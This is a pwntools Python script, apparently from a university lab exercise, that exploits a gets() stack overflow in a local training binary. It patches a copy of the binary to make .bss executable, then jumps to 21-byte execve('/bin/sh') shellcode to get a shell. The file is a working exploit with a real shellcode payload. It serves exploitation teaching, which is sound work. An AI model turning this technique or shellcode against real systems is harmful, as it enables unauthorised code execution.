#!/usr/bin/env python3
# 实验2A - ret2shellcode
# 漏洞: gets(buf) 溢出 + strncpy(buf2, buf, 100) 把输入复制到 .bss 的 buf2
# 条件: buf2 地址固定 0x0804a080 (No PIE)；shellcode 需要可执行内存
#
# 注意: 原版二进制依赖内核的 READ_IMPLIES_EXEC 让 .bss 可执行。Linux 5.8 之后
#       32 位进程不再自动获得该行为，.bss 是 rw-p，跳过去会 NX 段错误。
#       这里在副本上把数据段 LOAD 的 p_flags 由 RW(6) 改成 RWE(7)，
#       等价于课程环境（旧内核）下的效果，并在报告中说明。
import os
from pwn import *

context(arch='i386', os='linux', log_level='info')

CHALL = '/home/momoi/lab2a/challenges/pwn/linux/user-mode/stackoverflow/ret2shellcode/ret2shellcode-example'
ORIG  = os.path.join(CHALL, 'ret2shellcode')
COPY  = os.path.join(CHALL, 'ret2shellcode_rwx')
BUF2  = 0x0804a080

if not os.path.exists(COPY):
    data = bytearray(open(ORIG, 'rb').read())
    assert data[0xAC] == 6          # 数据段 LOAD 的 p_flags = RW
    data[0xAC] = 7                  # RW -> RWE
    open(COPY, 'wb').write(data)
    os.chmod(COPY, 0o755)
    log.info('已生成数据段可执行的副本: %s' % COPY)

# 经典 21 字节 execve("/bin/sh", NULL, NULL) shellcode
shellcode = b"\x31\xc9\xf7\xe1\xb0\x0b\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xcd\x80"
assert len(shellcode) <= 100 and b'\n' not in shellcode

payload = shellcode.ljust(112, b'A') + p32(BUF2)

p = process('./ret2shellcode_rwx', cwd=CHALL)
p.recvuntil(b'No system for you this time !!!\n')
p.sendline(payload)
sleep(0.5)
p.sendline(b'echo "[+] PWNED by ret2shellcode"; id; exit')
print(p.recvall(timeout=3).decode('latin-1', errors='replace'))
